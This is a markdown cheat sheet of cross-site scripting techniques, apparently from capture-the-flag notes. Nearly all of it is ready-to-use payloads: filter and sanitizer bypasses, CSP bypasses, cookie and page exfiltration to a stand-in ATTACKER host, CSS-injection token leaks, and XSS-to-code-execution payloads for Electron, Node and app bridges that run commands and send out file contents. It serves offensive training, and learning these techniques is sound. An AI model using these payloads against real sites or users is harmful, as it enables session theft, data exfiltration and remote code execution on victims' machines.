# XSS

## The Basics

1. Solve locally with the same browser family if possible.
2. If `fetch` is blocked, try `navigator.sendBeacon`, `XMLHttpRequest`, image, form, or redirect.
3. For bot challenges, first identify where the flag lives: cookie, URL, localStorage, admin page, or internal endpoint.
4. `SameSite=Lax` cookies need top-level navigation. Try `window.open`.
5. Keep the final bot payload short and reliable.

## Javascript

```javascript
//This is a 1 line comment
/* This is a multiline comment*/
#!This is a 1 line comment, but "#!" must be at the beginning of the line
-->This is a 1 line comment, but "-->" must be at the beginning of the line
```

## Pop Alert

```html
<svg/onload=alert(1)>
<img src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
<iframe srcdoc="<svg onload=alert(1)>"></iframe>
<a href="javascript:alert(1)">
<form action="javascript:alert(1)"><button>send</button></form>
<form id=x></form><button form="x" formaction="javascript:alert(1)">send</button>
<object data="data:text/html,<script>alert(5)</script>">
<iframe src="data:text/html,<script>alert(5)</script>"></iframe>
```

## Context Breakouts

Pick the payload based on where the input lands:

```html
<!-- HTML body -->
<img src=x onerror=alert(1)>

<!-- Double-quoted attribute -->
" autofocus onfocus=alert(1) x="

<!-- Single-quoted attribute -->
' autofocus onfocus=alert(1) x='

<!-- URL / href -->
javascript:alert(1)

<!-- Inside a JavaScript string -->
';alert(1);//
\';alert(1);//

<!-- Inside a template literal -->
${alert(1)}

<!-- Closing an existing tag -->
</script><svg onload=alert(1)>
--><svg onload=alert(1)>
```

Test in the same browser family as the bot; parser differences matter for attribute breakouts and mutation XSS.

## Bot Exfil

```html
<img src=x onerror="fetch('https://ATTACKER/?c='+document.cookie)">
<img src=x onerror="navigator.sendBeacon('https://ATTACKER/',document.cookie)">
<script>location='https://ATTACKER/?c='+encodeURIComponent(document.cookie)</script>
<script>fetch('/admin').then(r=>r.text()).then(x=>fetch('https://ATTACKER/',{method:'POST',body:x}))</script>
```

## Bot URL Flag

Use when the bot appends the flag to the visited URL.

```js
fetch("https://ATTACKER/?u=" + encodeURIComponent(location.href))
fetch("https://ATTACKER/?q=" + encodeURIComponent(location.search))
```

Leak via Referer when script is blocked but images/preload work:

```html
<img src="https://ATTACKER/seed.png">
```

Attacker response:

```http
Link: <https://ATTACKER/leak.png>; rel=preload; as=image; referrerpolicy=unsafe-url
```

## DOMPurify

```html
<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror=alert(1)>">
```

DOMPurify bypasses are version- and browser-specific. Identify the loaded version from `package.json`, source maps, or license comments, then test nested namespaces, forms, `<math>/<svg>` mutation, and `javascript:` URI handling in the same browser as the bot. Always inspect the sanitized HTML in the DOM inspector rather than trusting the raw response.

## Parentheses Filtered

```html
<svg onload=alert`1`>
<img src=x onerror=eval.call`${'alert\x281\x29'}`>
<iframe srcdoc="<script>top['al'+'ert']`1`</script>">
```

## DOM Sources / Sinks

```text
Sources: location, location.hash, location.search, document.URL, document.referrer, window.name, postMessage
Sinks: innerHTML, outerHTML, insertAdjacentHTML, document.write, eval, setTimeout, Function, location=
Search: innerHTML|insertAdjacentHTML|document.write|eval|postMessage|location.hash|window.name
```

## postMessage To Browser Bot

Use [Browser Security](browser-security.md) for the full postMessage/opener/CORS playbook.

Things to check:

```js
window.addEventListener("message", (event) => {
  // bad if no event.origin allowlist
  // bad if hidden action reaches eval / Function / AsyncFunction / fetch / DOM sinks
});
```

If a bot cookie is `SameSite=Lax`, embedding the target in an attacker iframe may not expose `document.cookie`. Open the vulnerable page as a top-level popup instead, then send `postMessage` to the popup. Top-level navigation makes Lax cookies available.

```js
popup.postMessage({type:"debug", code:"fetch('/admin').then(r=>r.text()).then(t=>fetch('https://ATTACKER/',{method:'POST',body:t}))"}, "*")
```

## XSS2RCE

Use when XSS lands inside a desktop wrapper, admin bot with Node/Electron APIs, or a webview with a native bridge.

For more JavaScript ways to reach `execSync`, see [Node.js](nodejs.md).

Check runtime:

```js
typeof require
typeof process
process?.versions
process?.versions?.electron
navigator.userAgent
Object.keys(window).filter(k => /electron|node|tauri|api|bridge|ipc|native|vscode|cordova/i.test(k))
```

Electron / NW.js direct Node:

```js
require('child_process').execSync('id').toString()
window.require('child_process').execSync('id').toString()
process.mainModule.require('child_process').execSync('id').toString()
module.constructor._load('child_process').execSync('id').toString()
require('fs').readFileSync('/flag.txt','utf8')
```

HTML payload:

```html
<img src=x onerror="fetch('https://ATTACKER/',{method:'POST',body:require('child_process').execSync('id').toString()})">
<script>fetch('https://ATTACKER/',{method:'POST',body:require('fs').readFileSync('/flag.txt','utf8')})</script>
```

If output is visible:

```html
<script>document.body.innerText=require('child_process').execSync('cat /flag.txt').toString()</script>
```

Preload / IPC bridge:

```js
Object.keys(window)
for (const k of Object.keys(window)) console.log(k, window[k])
```

Try common bridge names and actions:

```js
api.exec?.('id')
api.run?.('id')
api.open?.('/flag.txt')
electronAPI.exec?.('id')
electronAPI.readFile?.('/flag.txt')
window.native?.exec?.('id')
window.bridge?.send?.('exec', 'id')
window.ipcRenderer?.send?.('exec', 'id')
window.ipcRenderer?.invoke?.('exec', 'id').then(console.log)
```

postMessage to a preload listener:

```js
postMessage({type:'exec', cmd:'id'}, '*')
postMessage({action:'readFile', path:'/flag.txt'}, '*')
postMessage({type:'debug', code:"require('child_process').execSync('id').toString()"}, '*')
```

Electron exposed module but no `require`:

```js
electron.shell.openExternal('file:///flag.txt')
electron.ipcRenderer.invoke('exec', 'id').then(x=>fetch('https://ATTACKER/',{method:'POST',body:x}))
```

Tauri / Cordova / Capacitor-style bridge:

```js
window.__TAURI__?.invoke?.('read_file', {path:'/flag.txt'}).then(console.log)
window.__TAURI__?.shell?.Command?.create?.('id').execute().then(console.log)
cordova?.exec?.(console.log, console.log, 'File', 'readAsText', ['/flag.txt'])
Capacitor?.Plugins?.Filesystem?.readFile?.({path:'/flag.txt'}).then(console.log)
```

VS Code webview:

```js
const vscode = acquireVsCodeApi()
vscode.postMessage({type:'exec', command:'id'})
vscode.postMessage({type:'open', path:'/flag.txt'})
location = 'command:workbench.action.terminal.new'
```

Triage questions:

```text
1. Is Node available directly? require/process/module/window.require.
2. Is a preload bridge exposed? enumerate window keys.
3. Is there ipcRenderer send/invoke? brute action names from app JS.
4. Is file read enough? prefer fs/readFile over shell if flag is local.
5. If only browser context exists, pivot through postMessage/opener/CORS instead.
```

## Mutation XSS

[https://portswigger.net/research/bypassing-dompurify-again-with-mutation-xss ](https://portswigger.net/research/bypassing-dompurify-again-with-mutation-xss)

## XS Leak (CSS Injection)

Usually used to leak a nonce or CSRF token one character at a time:

```css
input[name="nonce"][value^="a"] { background: url("https://ATTACKER/?data=a"); display: block !important; }
input[name="nonce"][value^="b"] { background: url("https://ATTACKER/?data=b"); display: block !important; }
```

[0CTF 2023 newdiary writeup](https://waituck.sg/2023/12/11/0ctf-2023-newdiary-writeup.html)

Test style injection with attribute selectors on tokens in meta tags, hidden inputs, and link hrefs. CSS exfil requires the attacker origin to be allowed by `style-src`/`img-src` or a stylesheet import.

## CSS And Events

```html
<div oncontentvisibilityautostatechange=alert(1) style=display:block;content-visibility:auto>
aaaa
</div>

<p style="animation: x;" onanimationstart="alert()">XSS</p>
<p style="animation: x;" onanimationend="alert()">XSS</p>

<!-- Invisible overlay that triggers if anywhere on the page is clicked -->
<div style="position:fixed;top:0;right:0;bottom:0;left:0;background: rgba(0, 0, 0, 0.5);z-index: 5000;" onclick="alert(1)"></div>

<!-- Moving the mouse anywhere over the page triggers the event -->
<div style="position:fixed;top:0;right:0;bottom:0;left:0;background: rgba(0, 0, 0, 0.0);z-index: 5000;" onmouseover="alert(1)"></div>
```

## CSP Bypass

Read the policy first:

```bash
curl -sI http://HOST/ | grep -i content-security-policy
```

Look for:

```text
script-src 'unsafe-inline'      inline scripts allowed
script-src 'unsafe-eval'        eval/Function allowed
script-src *                    any script origin (not inline)
script-src data: blob:          data/blob scripts allowed
script-src 'self'               same-origin script files
script-src cdn.example          whitelisted CDN or JSONP domain
strict-dynamic                  host allowlist ignored when nonce/hash present
missing base-uri                <base> tag hijack
missing frame-ancestors         clickjacking
missing object-src              legacy plugin/object loading
```

### Base Tag Hijack

If HTML injection happens before a relative script tag and `base-uri` is missing:

```html
<base href="https://ATTACKER/">
```

Then the page's own relative scripts load from the attacker:

```html
<script src="/app.js"></script>
```

The injected `<base>` must come before the relative script tag in the document.

### Nonce Reuse

If a valid nonce is reflected, leaked through CSS/DOM, or reused across responses:

```html
<script nonce="KNOWN_NONCE">alert(1)</script>
```

When `'strict-dynamic'` is present, an allowed script can also create new script elements that inherit trust; look for script gadgets or DOM XSS sinks in already-allowed scripts.

### Whitelisted CDNs And JSONP

```html
<script src="https://allowed.example/jsonp?callback=alert(1)"></script>
<script src="https://allowed.example/angular.min.js"></script>
<div ng-app>{{constructor.constructor('alert(1)')()}}</div>
<script src="data:text/javascript,alert(1)"></script>
```

Notes:

- JSONP endpoints on an allowed origin execute the callback.
- Old AngularJS libraries on a whitelisted CDN can be abused with expressions when auto-bootstrap is possible.
- Hosted JS upload endpoints, source-map domains, and user-content CDNs may allow attacker-controlled scripts.
- `data:`/`blob:` script sources only work when the policy allows them.

### Open Redirects On Allowed Origins

If an allowed script origin has an open redirect or user-upload route:

```html
<script src="https://allowed.example/redirect?next=https://ATTACKER/x.js"></script>
<script src="https://allowed.example/uploads/ATTACKER.js"></script>
```

### Dangling Markup Exfil

When scripts are blocked but `img-src`/`form-action`/`connect-src` is loose, steal page contents through resource requests:

```html
<img src="https://ATTACKER/?leak=
<form action="https://ATTACKER/"><input name="token" value="
```

## CSP And Header References

- [HackTricks: CSP Bypass](https://book.hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass.html)
- [Content Security Policy Reference](https://content-security-policy.com/)

## Resources

* [https://portswigger.net/web-security/cross-site-scripting/cheat-sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
* [https://tinyxss.terjanq.me/](https://tinyxss.terjanq.me/)
* [https://hacktricks.boitatech.com.br/pentesting-web/xss-cross-site-scripting](https://hacktricks.boitatech.com.br/pentesting-web/xss-cross-site-scripting)
* [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20injection)
* [https://github.com/Pgaijin66/XSS-Payloads/blob/master/payload.txt](https://github.com/Pgaijin66/XSS-Payloads/blob/master/payload.txt)
* [https://github.com/materaj/xss-list](https://github.com/materaj/xss-list)
* [https://github.com/ismailtasdelen/xss-payload-list](https://github.com/ismailtasdelen/xss-payload-list)
* [https://gist.github.com/rvrsh3ll/09a8b933291f9f98e8ec](https://gist.github.com/rvrsh3ll/09a8b933291f9f98e8ec)
*   [https://netsec.expert/2020/02/01/xss-in-2020.html](https://netsec.expert/2020/02/01/xss-in-2020.html)
